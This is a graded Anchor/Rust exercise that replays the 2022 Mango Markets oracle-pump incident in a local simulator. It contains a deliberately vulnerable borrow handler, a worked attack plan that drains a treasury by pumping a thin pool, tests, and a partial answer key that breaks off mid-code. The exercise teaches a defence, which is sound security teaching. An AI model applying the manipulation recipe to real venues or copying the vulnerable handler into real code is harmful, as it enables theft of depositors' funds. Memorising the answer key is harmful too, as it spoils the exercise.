# Problem 1330: Mango Replay, Pump a Thin Market and Borrow Against the Gain

- **Difficulty:** Hard
- **Topics:** Anchor, incident replay, oracle manipulation, thin liquidity, perpetuals, unrealized PnL as collateral, constant product, LiteSVM
- **Source:** Original. Incident sources:
  [CFTC press release 8647-23](https://www.cftc.gov/PressRoom/PressReleases/8647-23) (the allegations against the trader),
  [CertiK: Mango Markets exploit analysis](https://www.certik.com/blog/mango-market) and
  [Rekt: Mango Markets](https://rekt.news/mango-markets-rekt/).
  Anchor's lamport and account-info API: [`AccountInfo`](https://docs.rs/anchor-lang/1.2.2/anchor_lang/prelude/struct.AccountInfo.html).

## Real-world context

**From security reviews:** Immunefi's review of 2026 Solana hacks reports that "6 in 10 critical vulnerabilities on Solana projects came after the first year" ([Immunefi: 2026 Solana hacks](https://immunefi.com/blog/research/2026-solana-hacks/)).

Lending and perpetual venues value collateral with an oracle, and auditors ask which markets feed that oracle, how
deep they are, and how much borrowing an unrealized gain may support. A protocol that has run for a year without
trouble can still hold an assumption like this one, and the Mango case shows what it costs when the assumption
breaks.

## Problem

**What happened.** On 11 October 2022 an attacker drained Mango Markets, a Solana trading venue. According to the
CFTC's complaint, he created two anonymous accounts and took large leveraged positions in a swap whose value
depended on the MNGO price (in USDC); analyses such as CertiK's describe one account as the long side and the
other as the short side. He then bought MNGO on the three exchanges that fed Mango's oracle; the oracle price
jumped more than 13-fold in about 30 minutes, which inflated the value of the position he held on one account. He used that inflated value as collateral to withdraw more than 110 million dollars
of other users' deposits, and the other account was left with a loss it could not pay. Part of the funds was
returned later. Amounts, mechanics and code below are heavily simplified.

**The simplified venue** (a `Venue` PDA, seeds `[b"venue"]`; its lamports above the rent minimum are the
deposits of all traders, the **treasury**):

- A **thin spot market** (bookkeeping only): `mngo_reserve` and `quote_reserve`, a constant-product pool without
  fee. The **oracle price** is its spot price, `price_of(mngo_reserve, quote_reserve)` =
  `quote_reserve * PRICE_SCALE / mngo_reserve` (lamports per MNGO unit, scaled by `PRICE_SCALE` = 1,000,000).
- A `Trader` (PDA `[b"trader", owner, id]`) has `cash` (lamports deposited, `deposit`), `mngo` (spot MNGO bought
  with `swap_quote_for_mngo`), a perpetual position `perp_size` (signed MNGO units, positive is long) with its
  `perp_entry` price, and `borrowed` lamports.
- `trade_perp(size)`: two flat traders, both owners signing, open opposite positions at the current oracle price
  (`long` gets `+size`, `short` gets `-size`). Each needs `cash >= notional * INITIAL_MARGIN_BPS / 10_000`, where
  `notional = size * price / PRICE_SCALE`.
- `unrealized_pnl(size, entry, price) = size * (price - entry) / PRICE_SCALE` (a negative gain for the losing side).
- `borrow(amount)` (**vulnerable, given**): pays `amount` lamports out of the treasury to the trader's owner when
  `borrowed + amount <= collateral_value * LTV_BPS / 10_000`, where `collateral_value = cash + unrealized_pnl`
  (never below zero) at the **current oracle price**.
- `borrow_checked(amount)`: the same handler, but with `capped_collateral_value` (**yours to write**).

**Your job, two parts.**

1. `attack(kit) -> Vec<Instruction>`: the instructions that the harness sends one by one, each as its own
   transaction signed only by the attacker. The attacker owns three traders that are already opened and empty
   (`kit.trader_a`, `kit.trader_b`, `kit.trader_pump`) and has `kit.budget` (`ATTACK_BUDGET`, 12 SOL) of his own
   money, no more. The treasury holds 100 SOL of other people's deposits. Drain at least `MIN_DRAIN` (40 SOL): the
   **last** instruction of your plan must be one `borrow` by trader B. Think about the order: the position must
   be opened at the price **before** the pump, and the pump must be paid by a trader whose cash is not needed
   elsewhere. (Why two position accounts? One side of the trade is a loss that nobody will ever pay; the
   other side is the profit that gets borrowed against.)
2. `capped_collateral_value(cash, unrealized_pnl) -> u128`, the collateral value used by `borrow_checked`:
   the trader's `cash` plus the unrealized PnL, but an unrealized **gain counts at most as much as the trader's own
   `cash`**; a loss counts in full; the result is never below zero. (This is a simple defence, not Mango's own
   patch: gains made at a price that one trader can move must not be able to dwarf his own deposit.)

Errors (the program's own start at 6000): `InsufficientCash` 6000, `PositionOpen` 6001, `InsufficientMargin` 6002,
`BorrowTooLarge` 6003, `TreasuryEmpty` 6004, `Overflow` 6005.

## Examples

```text
pool: mngo_reserve = 10_000_000_000, quote_reserve = 5_000_000_000 (5 SOL) -> price 500_000
capped_collateral_value(100, -30)    = 70      a loss counts in full
capped_collateral_value(100, -150)   = 0       never below zero
capped_collateral_value(100, 40)     = 140     a gain below the cash counts in full
capped_collateral_value(100, 1_000)  = 200     the gain counts as 100 at most
capped_collateral_value(0, 500)      = 0

a plan that works against `borrow` (its sizes are one possible choice):
  deposit 1.5 SOL into A, 1.5 SOL into B, 9 SOL into the pump trader;
  trade_perp(long = B, short = A, size = 30_000_000_000) at price 500_000 (notional 15 SOL, margin 1.5 SOL each);
  swap_quote_for_mngo(9 SOL) on the pump trader: the price rises to about 3_920_000;
  B's unrealized gain is about 102.6 SOL, so B may borrow about 52 SOL against 1.5 SOL of cash.
the same plan with borrow_checked: B's value is 1.5 + 1.5 = 3 SOL, so the limit is 1.5 SOL and the borrow fails with BorrowTooLarge.
```

## Constraints

- Do not change the program, the accounts, the constants or the tests. The attacker never signs for anyone else.
- `attack` may use the given helpers (`price_of`, `swap_out`, `unrealized_pnl`, `vulnerable_collateral_value`) and
  the constants; use `u128` for intermediate products.
- Money the attacker puts into the venue (deposits) must stay within `kit.budget`; the tests check it.

## Hints

1. The cash of one trader limits the notional it can hold: `notional <= cash * 10_000 / INITIAL_MARGIN_BPS`.
   Convert the notional to a size with `size = notional * PRICE_SCALE / price`.
2. Predict the borrow limit before you send anything: `swap_out` gives the MNGO that leaves the pool, `price_of`
   the new price, `unrealized_pnl` the gain, `vulnerable_collateral_value` the value, then apply `LTV_BPS`.
3. For `capped_collateral_value`: `unrealized_pnl.min(cash)` is the part of the gain (or the whole loss) that
   counts.

## Starter code

Write your code in [`anchor/practice/p1330_mango_oracle_pump_replay/src/lib.rs`](../anchor/practice/p1330_mango_oracle_pump_replay/src/lib.rs) (replace every `todo!(...)`, keep the tests unchanged), then build the program and run its tests:

```bash
cd anchor
cargo build-sbf --manifest-path practice/p1330_mango_oracle_pump_replay/Cargo.toml
cargo test -p p1330_mango_oracle_pump_replay_practice
```

```rust
use anchor_lang::prelude::*;
use anchor_lang::solana_program::instruction::Instruction;
use anchor_lang::system_program::{self, Transfer};
use anchor_lang::{InstructionData, ToAccountMetas};

declare_id!("Fj4LhBsbWhVcNp9ZsQZBKkZLZfPStEiDHtLBLvbd7vnh");

pub const SOL: u64 = 1_000_000_000;
/// Prices are lamports per MNGO unit times this scale.
pub const PRICE_SCALE: u64 = 1_000_000;
/// Initial margin of a perpetual position, in basis points of its notional.
pub const INITIAL_MARGIN_BPS: u64 = 1_000;
/// Loan-to-value: the share of the collateral value that may be borrowed, in basis points.
pub const LTV_BPS: u64 = 5_000;
/// The attacker's own money.
pub const ATTACK_BUDGET: u64 = 12 * SOL;
/// What the attack must take out of the treasury.
pub const MIN_DRAIN: u64 = 40 * SOL;

#[program]
pub mod p1330_mango_oracle_pump_replay {
    use super::*;

    pub fn initialize(
        ctx: Context<Initialize>,
        mngo_reserve: u64,
        quote_reserve: u64,
    ) -> Result<()> {
        ctx.accounts.venue.set_inner(Venue {
            mngo_reserve,
            quote_reserve,
        });
        Ok(())
    }

    pub fn open_trader(ctx: Context<OpenTrader>, id: u8) -> Result<()> {
        ctx.accounts.trader.set_inner(Trader {
            owner: ctx.accounts.owner.key(),
            id,
            cash: 0,
            mngo: 0,
            perp_size: 0,
            perp_entry: 0,
            borrowed: 0,
        });
        Ok(())
    }

    /// Moves `amount` lamports from the owner into the venue's treasury and credits the trader's cash.
    pub fn deposit(ctx: Context<Deposit>, amount: u64) -> Result<()> {
        system_program::transfer(
            CpiContext::new(
                ctx.accounts.system_program.key(),
                Transfer {
                    from: ctx.accounts.owner.to_account_info(),
                    to: ctx.accounts.venue.to_account_info(),
                },
            ),
            amount,
        )?;
        let trader = &mut ctx.accounts.trader;
        trader.cash = trader
            .cash
            .checked_add(amount)
            .ok_or(MarketError::Overflow)?;
        Ok(())
    }

    /// Buys MNGO from the thin pool with `quote_in` of the trader's cash.
    pub fn swap_quote_for_mngo(ctx: Context<Swap>, quote_in: u64) -> Result<()> {
        let venue = &mut ctx.accounts.venue;
        let trader = &mut ctx.accounts.trader;
        require!(quote_in <= trader.cash, MarketError::InsufficientCash);
        let out = swap_out(venue.mngo_reserve, venue.quote_reserve, quote_in);
        trader.cash -= quote_in;
        trader.mngo += out;
        venue.quote_reserve += quote_in;
        venue.mngo_reserve -= out;
        Ok(())
    }

    /// Opens opposite positions of `size` MNGO units at the current oracle price.
    pub fn trade_perp(ctx: Context<TradePerp>, size: u64) -> Result<()> {
        let price = ctx.accounts.venue.price();
        let notional = u128::from(size) * u128::from(price) / u128::from(PRICE_SCALE);
        let margin = notional * u128::from(INITIAL_MARGIN_BPS) / 10_000;
        let signed = i64::try_from(size).map_err(|_| MarketError::Overflow)?;
        for (trader, side) in [
            (&mut ctx.accounts.long, signed),
            (&mut ctx.accounts.short, -signed),
        ] {
            require!(trader.perp_size == 0, MarketError::PositionOpen);
            require!(
                u128::from(trader.cash) >= margin,
                MarketError::InsufficientMargin
            );
            trader.perp_size = side;
            trader.perp_entry = price;
        }
        Ok(())
    }

    /// Vulnerable: unrealized gains at the oracle price count in full.
    pub fn borrow(ctx: Context<Borrow>, amount: u64) -> Result<()> {
        let trader = &ctx.accounts.trader;
        let pnl = unrealized_pnl(
            trader.perp_size,
            trader.perp_entry,
            ctx.accounts.venue.price(),
        );
        let value = vulnerable_collateral_value(trader.cash, pnl);
        borrow_against(ctx.accounts, value, amount)
    }

    /// The same handler with the capped collateral value.
    pub fn borrow_checked(ctx: Context<Borrow>, amount: u64) -> Result<()> {
        let trader = &ctx.accounts.trader;
        let pnl = unrealized_pnl(
            trader.perp_size,
            trader.perp_entry,
            ctx.accounts.venue.price(),
        );
        let value = capped_collateral_value(trader.cash, pnl);
        borrow_against(ctx.accounts, value, amount)
    }
}

fn borrow_against(accounts: &mut Borrow, value: u128, amount: u64) -> Result<()> {
    let limit = value * u128::from(LTV_BPS) / 10_000;
    let new_debt = u128::from(accounts.trader.borrowed) + u128::from(amount);
    require!(new_debt <= limit, MarketError::BorrowTooLarge);
    let venue = accounts.venue.to_account_info();
    let reserve = Rent::get()?.minimum_balance(venue.data_len());
    require!(
        amount <= venue.lamports().saturating_sub(reserve),
        MarketError::TreasuryEmpty
    );
    **venue.try_borrow_mut_lamports()? -= amount;
    **accounts.owner.to_account_info().try_borrow_mut_lamports()? += amount;
    accounts.trader.borrowed += amount;
    Ok(())
}

/// The oracle: the spot price of the pool, scaled by `PRICE_SCALE`.
pub fn price_of(mngo_reserve: u64, quote_reserve: u64) -> u64 {
    u64::try_from(u128::from(quote_reserve) * u128::from(PRICE_SCALE) / u128::from(mngo_reserve))
        .unwrap_or(u64::MAX)
}

/// MNGO that leaves a constant-product pool (no fee) when `quote_in` enters it; rounding favours the pool.
pub fn swap_out(mngo_reserve: u64, quote_reserve: u64, quote_in: u64) -> u64 {
    let k = u128::from(mngo_reserve) * u128::from(quote_reserve);
    let new_quote = u128::from(quote_reserve) + u128::from(quote_in);
    let new_mngo = k.div_ceil(new_quote);
    // new_mngo <= mngo_reserve, so the difference fits in a u64.
    u64::try_from(u128::from(mngo_reserve) - new_mngo).unwrap_or(0)
}

/// The gain of a position of `size` (signed) opened at `entry`, at `price`; negative for a loss.
pub fn unrealized_pnl(size: i64, entry: u64, price: u64) -> i128 {
    i128::from(size) * (i128::from(price) - i128::from(entry)) / i128::from(PRICE_SCALE)
}

/// `cash + unrealized_pnl`, never below zero: gains count in full.
pub fn vulnerable_collateral_value(cash: u64, unrealized_pnl: i128) -> u128 {
    (i128::from(cash) + unrealized_pnl).max(0).unsigned_abs()
}

/// `cash + unrealized_pnl`, never below zero, where a gain counts at most as much as `cash`.
pub fn capped_collateral_value(cash: u64, unrealized_pnl: i128) -> u128 {
    todo!("Write your solution here")
}

/// The address of the venue.
pub fn venue_address() -> Pubkey {
    Pubkey::find_program_address(&[b"venue"], &crate::ID).0
}

/// The address of the trader `id` of `owner`.
pub fn trader_address(owner: &Pubkey, id: u8) -> Pubkey {
    Pubkey::find_program_address(&[b"trader", owner.as_ref(), &[id]], &crate::ID).0
}

#[derive(Accounts)]
pub struct Initialize<'info> {
    #[account(init, payer = payer, space = 8 + Venue::INIT_SPACE, seeds = [b"venue"], bump)]
    pub venue: Account<'info, Venue>,
    #[account(mut)]
    pub payer: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
#[instruction(id: u8)]
pub struct OpenTrader<'info> {
    #[account(
        init,
        payer = owner,
        space = 8 + Trader::INIT_SPACE,
        seeds = [b"trader", owner.key().as_ref(), &[id]],
        bump
    )]
    pub trader: Account<'info, Trader>,
    #[account(mut)]
    pub owner: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct Deposit<'info> {
    #[account(mut, seeds = [b"venue"], bump)]
    pub venue: Account<'info, Venue>,
    #[account(mut, has_one = owner)]
    pub trader: Account<'info, Trader>,
    #[account(mut)]
    pub owner: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct Swap<'info> {
    #[account(mut, seeds = [b"venue"], bump)]
    pub venue: Account<'info, Venue>,
    #[account(mut, has_one = owner)]
    pub trader: Account<'info, Trader>,
    pub owner: Signer<'info>,
}

#[derive(Accounts)]
pub struct TradePerp<'info> {
    #[account(seeds = [b"venue"], bump)]
    pub venue: Account<'info, Venue>,
    #[account(mut, constraint = long.owner == long_owner.key())]
    pub long: Account<'info, Trader>,
    #[account(mut, constraint = short.owner == short_owner.key())]
    pub short: Account<'info, Trader>,
    pub long_owner: Signer<'info>,
    pub short_owner: Signer<'info>,
}

#[derive(Accounts)]
pub struct Borrow<'info> {
    #[account(mut, seeds = [b"venue"], bump)]
    pub venue: Account<'info, Venue>,
    #[account(mut, has_one = owner)]
    pub trader: Account<'info, Trader>,
    #[account(mut)]
    pub owner: Signer<'info>,
}

#[account]
#[derive(InitSpace)]
pub struct Venue {
    /// The thin spot market that the oracle reads.
    pub mngo_reserve: u64,
    pub quote_reserve: u64,
}

impl Venue {
    pub fn price(&self) -> u64 {
        price_of(self.mngo_reserve, self.quote_reserve)
    }
}

#[account]
#[derive(InitSpace)]
pub struct Trader {
    pub owner: Pubkey,
    pub id: u8,
    /// Lamports deposited and not yet spent in the pool.
    pub cash: u64,
    /// Spot MNGO bought from the pool (not counted as collateral).
    pub mngo: u64,
    /// Signed MNGO units: positive is long.
    pub perp_size: i64,
    pub perp_entry: u64,
    pub borrowed: u64,
}

#[error_code]
pub enum MarketError {
    #[msg("the trader's cash is below the amount")]
    InsufficientCash,
    #[msg("the trader already has a perpetual position")]
    PositionOpen,
    #[msg("a trader's cash is below the initial margin")]
    InsufficientMargin,
    #[msg("the borrow exceeds the loan-to-value limit")]
    BorrowTooLarge,
    #[msg("the treasury cannot pay this amount")]
    TreasuryEmpty,
    #[msg("arithmetic overflow")]
    Overflow,
}

/// What the attacker has to work with.
#[derive(Clone, Debug)]
pub struct Kit {
    /// Signs every step; owns the three traders.
    pub attacker: Pubkey,
    pub venue: Pubkey,
    /// Opened and empty. `trader_a` and `trader_b` are meant for the two sides of the position, `trader_pump` for the buying.
    pub trader_a: Pubkey,
    pub trader_b: Pubkey,
    pub trader_pump: Pubkey,
    /// The pool before the attack.
    pub pool_mngo: u64,
    pub pool_quote: u64,
    /// Lamports in the treasury that a borrow can take.
    pub treasury: u64,
    /// The attacker's own money: the deposits must not exceed it.
    pub budget: u64,
}

/// The attack: deposits, the position, the pump and the final `borrow` of trader B.
pub fn attack(kit: &Kit) -> Vec<Instruction> {
    todo!("Write your solution here")
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```rust
#[cfg(test)]
mod tests {
    use super::*;
    use anchor_lang::{AccountDeserialize, Discriminator};
    use test_utils::*;

    const SYSTEM: Pubkey = anchor_lang::system_program::ID;
    const POOL_MNGO: u64 = 10_000_000_000;
    const POOL_QUOTE: u64 = 5 * SOL;
    const TREASURY: u64 = 100 * SOL;

    struct World {
        svm: LiteSVM,
        attacker: Keypair,
        alice: Keypair,
        kit: Kit,
    }

    fn ix(accounts: Vec<AccountMeta>, data: Vec<u8>) -> Instruction {
        Instruction {
            program_id: ID,
            accounts,
            data,
        }
    }

    fn open_trader(svm: &mut LiteSVM, owner: &Keypair, id: u8) -> Pubkey {
        let trader = trader_address(&owner.pubkey(), id);
        let open = ix(
            accounts::OpenTrader {
                trader,
                owner: owner.pubkey(),
                system_program: SYSTEM,
            }
            .to_account_metas(None),
            instruction::OpenTrader { id }.data(),
        );
        send(svm, owner, &[open], &[]).expect("open_trader");
        trader
    }

    fn deposit(svm: &mut LiteSVM, owner: &Keypair, trader: Pubkey, amount: u64) {
        let deposit = ix(
            accounts::Deposit {
                venue: venue_address(),
                trader,
                owner: owner.pubkey(),
                system_program: SYSTEM,
            }
            .to_account_metas(None),
            instruction::Deposit { amount }.data(),
        );
        send(svm, owner, &[deposit], &[]).expect("deposit");
    }

    fn venue_lamports(svm: &LiteSVM) -> u64 {
        svm.get_account(&venue_address()).expect("venue").lamports
    }

    /// The venue with a thin pool and 100 SOL of Alice's deposits; the attacker holds exactly his budget
    /// (plus 0.2 SOL for rent and fees) and three opened, empty traders.
    fn world() -> World {
        let (mut svm, payer) = test_utils::setup!(ID);
        let init = ix(
            accounts::Initialize {
                venue: venue_address(),
                payer: payer.pubkey(),
                system_program: SYSTEM,
            }
            .to_account_metas(None),
            instruction::Initialize {
                mngo_reserve: POOL_MNGO,
                quote_reserve: POOL_QUOTE,
            }
            .data(),
        );
        send(&mut svm, &payer, &[init], &[]).expect("initialize");
        let alice = funded_keypair(&mut svm, TREASURY + SOL);
        let alice_trader = open_trader(&mut svm, &alice, 0);
        deposit(&mut svm, &alice, alice_trader, TREASURY);

        let attacker = funded_keypair(&mut svm, ATTACK_BUDGET + 200_000_000);
        let trader_a = open_trader(&mut svm, &attacker, 0);
        let trader_b = open_trader(&mut svm, &attacker, 1);
        let trader_pump = open_trader(&mut svm, &attacker, 2);
        let rent = svm.minimum_balance_for_rent_exemption(8 + Venue::INIT_SPACE);
        let kit = Kit {
            attacker: attacker.pubkey(),
            venue: venue_address(),
            trader_a,
            trader_b,
            trader_pump,
            pool_mngo: POOL_MNGO,
            pool_quote: POOL_QUOTE,
            treasury: venue_lamports(&svm) - rent,
            budget: ATTACK_BUDGET,
        };
        assert_eq!(kit.treasury, TREASURY);
        World {
            svm,
            attacker,
            alice,
            kit,
        }
    }

    fn trader(svm: &LiteSVM, address: Pubkey) -> Trader {
        let account = svm.get_account(&address).expect("trader");
        Trader::try_deserialize(&mut account.data.as_slice()).expect("a Trader")
    }

    fn venue(svm: &LiteSVM) -> Venue {
        let account = svm.get_account(&venue_address()).expect("venue");
        Venue::try_deserialize(&mut account.data.as_slice()).expect("a Venue")
    }

    /// Sends every instruction as its own transaction signed by the attacker.
    fn run(w: &mut World, steps: &[Instruction]) -> Vec<TransactionResult> {
        steps
            .iter()
            .map(|step| send(&mut w.svm, &w.attacker, std::slice::from_ref(step), &[]))
            .collect()
    }

    fn index_of(steps: &[Instruction], discriminator: &[u8]) -> usize {
        steps
            .iter()
            .position(|step| step.data.starts_with(discriminator))
            .expect("the plan has this instruction")
    }

    #[test]
    fn capped_collateral_value_counts_losses_and_caps_gains() {
        assert_eq!(capped_collateral_value(100, -30), 70);
        assert_eq!(capped_collateral_value(100, -150), 0);
        assert_eq!(capped_collateral_value(100, 0), 100);
        assert_eq!(capped_collateral_value(100, 40), 140);
        assert_eq!(capped_collateral_value(100, 100), 200);
        assert_eq!(capped_collateral_value(100, 1_000), 200);
        assert_eq!(capped_collateral_value(0, 500), 0);
        assert_eq!(
            capped_collateral_value(u64::MAX, i128::from(u64::MAX) * 3),
            u128::from(u64::MAX) * 2
        );
    }

    #[test]
    fn pumping_a_thin_market_then_borrowing_drains_the_treasury() {
        let mut w = world();
        let before = venue(&w.svm);
        let treasury_before = venue_lamports(&w.svm);
        let plan = attack(&w.kit);
        for (i, result) in run(&mut w, &plan).into_iter().enumerate() {
            result.unwrap_or_else(|e| panic!("step {} failed: {e:?}", i + 1));
        }

        let after = venue(&w.svm);
        assert!(
            after.price() >= 5 * before.price(),
            "the oracle price must have been pumped at least 5x: {} -> {}",
            before.price(),
            after.price()
        );
        let b = trader(&w.svm, w.kit.trader_b);
        let a = trader(&w.svm, w.kit.trader_a);
        assert!(b.perp_size > 0 && a.perp_size == -b.perp_size);
        assert_eq!(
            b.perp_entry,
            before.price(),
            "opened at the price before the pump"
        );
        assert!(
            b.borrowed >= MIN_DRAIN,
            "borrowed only {} lamports, need {MIN_DRAIN}",
            b.borrowed
        );
        let own_money = a.cash
            + b.cash
            + trader(&w.svm, w.kit.trader_pump).cash
            + (after.quote_reserve - before.quote_reserve);
        assert_eq!(
            treasury_before + own_money - venue_lamports(&w.svm),
            b.borrowed,
            "every borrowed lamport left the venue (the attacker's own deposits stayed)"
        );
        assert!(own_money <= ATTACK_BUDGET, "spent {own_money} of own money");
        assert!(
            b.borrowed > 3 * own_money,
            "the attack must pay: borrowed {} for {own_money} of own money",
            b.borrowed
        );
    }

    #[test]
    fn the_attack_is_signed_by_the_attacker_alone_and_ends_with_a_borrow() {
        let w = world();
        let plan = attack(&w.kit);
        for (i, step) in plan.iter().enumerate() {
            assert_eq!(step.program_id, ID, "step {} calls this program", i + 1);
            for meta in step.accounts.iter().filter(|m| m.is_signer) {
                assert_eq!(
                    meta.pubkey,
                    w.attacker.pubkey(),
                    "step {} needs a foreign signature",
                    i + 1
                );
            }
        }
        let last = plan.last().expect("a plan");
        assert!(last.data.starts_with(instruction::Borrow::DISCRIMINATOR));
        assert_eq!(
            plan.iter()
                .filter(|s| s.data.starts_with(instruction::Borrow::DISCRIMINATOR))
                .count(),
            1,
            "exactly one borrow"
        );
    }

    #[test]
    fn the_capped_handler_rejects_the_same_plan() {
        let mut w = world();
        let treasury_before = venue_lamports(&w.svm);
        let mut plan = attack(&w.kit);
        let at = index_of(&plan, instruction::Borrow::DISCRIMINATOR);
        let amount = u64::from_le_bytes(plan[at].data[8..16].try_into().expect("an amount"));
        plan[at].data = instruction::BorrowChecked { amount }.data();

        let results = run(&mut w, &plan);
        assert!(
            results[..at].iter().all(|r| r.is_ok()),
            "deposits, position and pump still work"
        );
        assert_eq!(
            custom_error(&results[at]),
            Some(u32::from(MarketError::BorrowTooLarge))
        );
        assert_eq!(trader(&w.svm, w.kit.trader_b).borrowed, 0);
        let after = venue(&w.svm);
        let own_money = trader(&w.svm, w.kit.trader_a).cash
            + trader(&w.svm, w.kit.trader_b).cash
            + trader(&w.svm, w.kit.trader_pump).cash
            + (after.quote_reserve - POOL_QUOTE);
        assert_eq!(
            venue_lamports(&w.svm),
            treasury_before + own_money,
            "nothing left the treasury: it only gained the attacker's deposits"
        );
    }

    #[test]
    fn with_the_cap_a_pumped_gain_supports_borrowing_only_the_traders_own_cash() {
        let mut w = world();
        let plan = attack(&w.kit);
        let at = index_of(&plan, instruction::Borrow::DISCRIMINATOR);
        for result in run(&mut w, &plan[..at]) {
            result.expect("the attack up to the borrow");
        }
        let b = trader(&w.svm, w.kit.trader_b);
        let pnl = unrealized_pnl(b.perp_size, b.perp_entry, venue(&w.svm).price());
        assert!(
            pnl >= i128::from(b.cash),
            "the gain dwarfs the cash: {pnl} vs {}",
            b.cash
        );

        let borrow_checked = |amount: u64| {
            ix(
                accounts::Borrow {
                    venue: venue_address(),
                    trader: w.kit.trader_b,
                    owner: w.attacker.pubkey(),
                }
                .to_account_metas(None),
                instruction::BorrowChecked { amount }.data(),
            )
        };
        // value = cash + cash, LTV 50%: the limit is exactly the trader's own cash.
        let too_much = send(&mut w.svm, &w.attacker, &[borrow_checked(b.cash + 1)], &[]);
        assert_eq!(
            custom_error(&too_much),
            Some(u32::from(MarketError::BorrowTooLarge))
        );
        send(&mut w.svm, &w.attacker, &[borrow_checked(b.cash)], &[])
            .expect("his own cash may be borrowed");
        assert_eq!(trader(&w.svm, w.kit.trader_b).borrowed, b.cash);
    }

    #[test]
    fn honest_borrowing_still_works_with_the_cap() {
        let mut w = world();
        let alice_trader = trader_address(&w.alice.pubkey(), 0);
        let borrow = |w: &mut World, amount: u64| {
            let step = ix(
                accounts::Borrow {
                    venue: venue_address(),
                    trader: alice_trader,
                    owner: w.alice.pubkey(),
                }
                .to_account_metas(None),
                instruction::BorrowChecked { amount }.data(),
            );
            send(&mut w.svm, &w.alice, &[step], &[])
        };
        // 100 SOL of cash, no position: the limit is 50 SOL.
        borrow(&mut w, 30 * SOL).expect("within the limit");
        borrow(&mut w, 20 * SOL).expect("exactly the limit");
        let result = borrow(&mut w, 1);
        assert_eq!(
            custom_error(&result),
            Some(u32::from(MarketError::BorrowTooLarge))
        );
        assert_eq!(trader(&w.svm, alice_trader).borrowed, 50 * SOL);
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** The collateral value of a trader depends on one number, the oracle price, and the oracle is the
price of a thin pool that anyone can move by trading in it. Unrealized profit is not money: it only exists
at the price the pump produced, and the pump costs much less than the borrowing it unlocks (here 12 SOL
against about 52 SOL). Opening the position before the pump makes the gain; borrowing right after turns it into
lamports before the price can fall back; the account on the other side of the trade holds the matching loss
and is simply abandoned, which is the bad debt.

Defences are about breaking one link: an oracle that cannot be moved by one trader (deeper markets, a median of
many sources, a time-weighted price, a confidence check), a cap on how much unrealized profit supports borrowing
(the one written here: the gain counts at most as much as the trader's own cash, so `LTV_BPS` = 50% of
`2 * cash` lets him borrow at most his own cash), or a net-borrow limit per period.

**Rust concepts:** `u128` arithmetic for products of `u64` values, `i128` signed values with `Ord::min`,
`u128::unsigned_abs`, Anchor constraints (`has_one`, `seeds`), moving lamports between accounts with
`try_borrow_mut_lamports`, `Rent::get`, generated `accounts::` and `instruction::` modules.

```rust
use anchor_lang::prelude::*;
use anchor_lang::solana_program::instruction::Instruction;
use anchor_lang::system_program::{self, Transfer};
use anchor_lang::{InstructionData, ToAccountMetas};

declare_id!("Fj4LhBsbWhVcNp9ZsQZBKkZLZfPStEiDHtLBLvbd7vnh");

pub const SOL: u64 = 1_000_000_000;
/// Prices are lamports per MNGO unit times this scale.
pub const PRICE_SCALE: u64 = 1_000_000;
/// Initial margin of a perpetual position, in basis points of its notional.
pub const INITIAL_MARGIN_BPS: u64 = 1_000;
/// Loan-to-value: the share of the collateral value that may be borrowed, in basis points.
pub const LTV_BPS: u64 = 5_000;
/// The attacker's own money.
pub const ATTACK_BUDGET: u64 = 12 * SOL;
/// What the attack must take out of the treasury.
pub const MIN_DRAIN: u64 = 40 * SOL;

#[program]
pub mod p1330_mango_oracle_pump_replay {
    use super::*;

    pub fn initialize(
        ctx: Context<Initialize>,
        mngo_reserve: u64,
        quote_reserve: u64,
    ) -> Result<()> {
        ctx.accounts.venue.set_inner(Venue {
            mngo_reserve,
            quote_reserve,
        });
        Ok(())
    }

    pub fn open_trader(ctx: Context<OpenTrader>, id: u8) -> Result<()> {
        ctx.accounts.trader.set_inner(Trader {
            owner: ctx.accounts.owner.key(),
            id,
            cash: 0,
            mngo: 0,
            perp_size: 0,
            perp_entry: 0,
            borrowed: 0,
        });
        Ok(())
    }

    /// Moves `amount` lamports from the owner into the venue's treasury and credits the trader's cash.
    pub fn deposit(ctx: Context<Deposit>, amount: u64) -> Result<()> {
        system_program::transfer(
            CpiContext::new(
                ctx.accounts.system_program.key(),
                Transfer {
                    from: ctx.accounts.owner.to_account_info(),
                    to: ctx.accounts.venue.to_account_info(),
                },
            ),
            amount,
        )?;
        let trader = &mut ctx.accounts.trader;
        trader.cash = trader
            .cash
            .checked_add(amount)
            .ok_or(MarketError::Overflow)?;
        Ok(())
    }

    /// Buys MNGO from the thin pool with `quote_in` of the trader's cash.
    pub fn swap_quote_for_mngo(ctx: Context<Swap>, quote_in: u64) -> Result<()> {
        let venue = &mut ctx.accounts.venue;
        let trader = &mut ctx.accounts.trader;
        require!(quote_in <= trader.cash, MarketError::InsufficientCash);
        let out = swap_out(venue.mngo_reserve, venue.quote_reserve, quote_in);
        trader.cash -= quote_in;
        trader.mngo += out;
        venue.quote_reserve += quote_in;
        venue.mngo_reserve -= out;
        Ok(())
    }

    /// Opens opposite positions of `size` MNGO units at the current oracle price.
    pub fn trade_perp(ctx: Context<TradePerp>, size: u64) -> Result<()> {
        let price = ctx.accounts.venue.price();
        let notional = u128::from(size) * u128::from(price) / u128::from(PRICE_SCALE);
        let margin = notional * u128::from(INITIAL_MARGIN_BPS) / 10_000;
        let signed = i64::try_from(size).map_err(|_| MarketError::Overflow)?;
        for (trader, side) in [
            (&mut ctx.accounts.long, signed),
            (&mut ctx.accounts.short, -signed),
        ] {
            require!(trader.perp_size == 0, MarketError::PositionOpen);
            require!(
                u128::from(trader.cash) >= margin,
                MarketError::InsufficientMargin
            );
            trader.perp_size = side;
            trader.perp_entry = price;
        }
        Ok(())
    }

    /// Vulnerable: unrealized gains at the oracle price count in full.
    pub fn borrow(ctx: Context<Borrow>, amount: u64) -> Result<()> {
        let trader = &ctx.accounts.trader;
        let pnl = unrealized_pnl(
            trader.perp_size,
            trader.perp_entry,
            ctx.accounts.venue.price(),
        );
        let value = vulnerable_collateral_value(trader.cash, pnl);
        borrow_against(ctx.accounts, value, amount)
    }

    /// The same handler with the capped collateral value.
    pub fn borrow_checked(ctx: Context<Borrow>, amount: u64) -> Result<()> {
        let trader = &ctx.accounts.trader;
        let pnl = unrealized_pnl(
            trader.perp_size,
            trader.perp_entry,
            ctx.accounts.venue.price(),
        );
